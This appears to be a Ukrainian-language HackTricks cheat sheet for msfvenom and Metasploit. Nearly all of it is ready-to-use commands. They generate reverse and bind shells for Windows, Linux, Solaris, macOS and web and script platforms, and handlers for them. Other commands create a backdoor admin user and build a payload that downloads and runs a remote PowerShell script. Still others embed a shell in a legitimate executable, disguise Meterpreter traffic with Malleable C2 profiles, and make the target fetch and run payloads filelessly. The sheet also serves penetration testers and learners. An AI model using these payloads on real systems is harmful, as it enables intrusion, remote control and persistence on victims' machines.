# <span class="translation-source-anchor" id="msfvenom---cheatsheet"></span>MSFVenom — шпаргалка

{{#include ../../banners/hacktricks-training.md}}

---

## <span class="translation-source-anchor" id="basic-msfvenom"></span>Основи msfvenom

`msfvenom -p <PAYLOAD> -e <ENCODER> -f <FORMAT> -i <ENCODE COUNT> LHOST=<IP>`

Використовуйте `-a`, щоб вибрати архітектуру корисного навантаження, і `--platform`, щоб вибрати цільову платформу.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="listing"></span>Перелік

```bash
msfvenom -l payloads #Payloads
msfvenom -l encoders #Encoders
```

Ці команди виводять перелік модулів корисного навантаження та кодерів, доступних у встановленому фреймворку.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="common-params-when-creating-a-shellcode"></span>Поширені параметри під час створення шелкодів

```bash
-b "\x00\x0a\x0d"
-f c
-e x86/shikata_ga_nai -i 5
EXITFUNC=thread
PrependSetuid=True #Use this to create a shellcode that will execute something with SUID
```

Тут показано прапорці для вибору заборонених символів, формату виводу, кодера та кількості ітерацій кодування.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="https-meterpreter-traffic-shaping"></span>Формування трафіку Meterpreter через HTTP(S)

У Metasploit 6.5 додано параметр `MALLEABLEC2` для реверсних HTTP(S)-корисних навантажень Meterpreter зі стадіями та без них. Профіль може змінювати URI, агенти користувача, заголовки запитів і відповідей, розташування ідентифікатора з’єднання, а також підтримувані кодування й обгортки тіла запиту. Згенероване корисне навантаження та його обробник мають завантажувати **той самий локальний профіль**. Початковий запит корисного навантаження зі стадіями для отримання стадії Meterpreter не формується за профілем, тому, якщо перший запит також має відповідати профілю, використовуйте корисне навантаження без стадій, наприклад `windows/x64/meterpreter_reverse_https`.<sup>[[3]](#references)</sup>

```bash
msfvenom -p windows/x64/meterpreter_reverse_https \
  LHOST=10.10.10.10 LPORT=443 MALLEABLEC2=/opt/profiles/web.profile \
  -f exe -o reverse_https.exe
```

Налаштуйте відповідний обробник із тим самим корисним навантаженням і профілем:<sup>[[3]](#references)</sup>

```text
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_https
set LHOST 10.10.10.10
set LPORT 443
set MALLEABLEC2 /opt/profiles/web.profile
run
```

На трафік впливають лише директиви, задокументовані як реалізовані; непідтримувані блоки профілю можуть успішно розбиратися, але не впливати на роботу.<sup>[[3]](#references)</sup>

## **Windows**

### <span class="translation-source-anchor" id="reverse-shell"></span>**Зворотна оболонка**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### <span class="translation-source-anchor" id="bind-shell"></span>Оболонка з прив’язкою до порту

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### <span class="translation-source-anchor" id="create-user"></span>Створення користувача

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### <span class="translation-source-anchor" id="cmd-shell"></span>Оболонка CMD

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### <span class="translation-source-anchor" id="execute-command"></span>**Виконання команди**

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### <span class="translation-source-anchor" id="encoder"></span>Кодер

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

> **Кодування — це не ухилення від антивірусів:** кодери, як-от `x86/shikata_ga_nai`, призначені переважно для дотримання обмежень щодо заборонених символів. Повторне кодування не є надійним способом ухилення від антивірусів.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="embedded-inside-executable"></span>Вбудовано у виконуваний файл

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

## <span class="translation-source-anchor" id="linux-payloads"></span>Корисні навантаження Linux

### <span class="translation-source-anchor" id="reverse-shell-1"></span>Зворотна оболонка

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### <span class="translation-source-anchor" id="bind-shell-1"></span>Оболонка з прив’язкою

```bash
msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f elf > bind.elf
```

### SunOS (Solaris)

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

## <span class="translation-source-anchor" id="mac-payloads"></span>**Корисні навантаження для MAC**

### <span class="translation-source-anchor" id="reverse-shell-2"></span>**Зворотна оболонка:**

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### <span class="translation-source-anchor" id="bind-shell-2"></span>**Оболонка з прив’язкою**

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

## <span class="translation-source-anchor" id="web-based-payloads"></span>**Корисні навантаження для вебсередовища**

### **PHP**

#### <span class="translation-source-anchor" id="reverse-shell-3"></span>Зворотна оболон**к**а

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.php
cat shell.php | pbcopy && echo '<?php ' | tr -d '\n' > shell.php && pbpaste >> shell.php
```

### ASP/x

#### <span class="translation-source-anchor" id="reverse-shell-4"></span>Зворотна оболонка

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f asp >reverse.asp
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f aspx >reverse.aspx
```

### JSP

#### <span class="translation-source-anchor" id="reverse-shell-5"></span>Зворотна оболонка

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f raw> reverse.jsp
```

### WAR

#### <span class="translation-source-anchor" id="reverse-shell-6"></span>Зворотна оболонка

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f war > reverse.war
```

### NodeJS

```bash
msfvenom -p nodejs/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port)
```

## <span class="translation-source-anchor" id="script-language-payloads"></span>**Корисні навантаження мовами сценаріїв**

### **Perl**

```bash
msfvenom -p cmd/unix/reverse_perl LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.pl
```

### **Python**

```bash
msfvenom -p cmd/unix/reverse_python LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.py
```

### **Bash**

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<Local IP Address> LPORT=<Local Port> -f raw > shell.sh
```

## <span class="translation-source-anchor" id="fetch-payload-adapters"></span>Адаптери для завантаження корисних навантажень

Адаптери завантаження формують команду, яка змушує доступну утиліту на цільовій системі завантажити й виконати базове нативне корисне навантаження. Їхні назви мають формат `cmd/<platform>/<fetch-protocol>/<served-payload>`; доступні адаптери HTTP(S), SMB і TFTP, а вибір засобу завантаження залежить від цільової платформи.<sup>[[2]](#references)</sup>

Наприклад, згенеруйте команду `wget` для Linux, яка отримує корисне навантаження Meterpreter для x64 через порт 8080 і встановлює зворотне з’єднання через порт 4444:<sup>[[2]](#references)</sup>

```bash
msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp \
  FETCH_COMMAND=WGET FETCH_SRVHOST=10.10.10.10 FETCH_SRVPORT=8080 \
  LHOST=10.10.10.10 LPORT=4444 -f raw
```

Запустіть **обробник завантаження** з тими самими налаштуваннями: він розміщує згенерований ELF-файл і запускає обробник для розміщеного корисного навантаження Meterpreter:<sup>[[2]](#references)</sup>

```text
use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
set FETCH_COMMAND WGET
set FETCH_SRVHOST 10.10.10.10
set FETCH_SRVPORT 8080
set LHOST 10.10.10.10
set LPORT 4444
to_handler
```

Корисні залежні параметри: `FETCH_PIPE=true` — щоб за підтримки виводити коротшу команду HTTP(S), а також `FETCH_FILELESS=shell`, `shell-search` або `python3.8+` — щоб виконувати Linux ELF з анонімного файлового дескриптора. Безфайлові режими потребують ядра Linux версії 3.17 або новішої; перевірте точний адаптер за допомогою `msfvenom -p <FETCH_PAYLOAD> --list-options`, оскільки підтримувані комбінації різняться.<sup>[[2]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Як користуватися msfvenom](https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom/eb69bce6cf0d2ba0e876c57b87793bf31c915bb7)
- [2] [Як користуватися Fetch Payloads](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html)
- [3] [Профілі Malleable C2](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-malleable-c2-profiles.html)
{{#include ../../banners/hacktricks-training.md}}
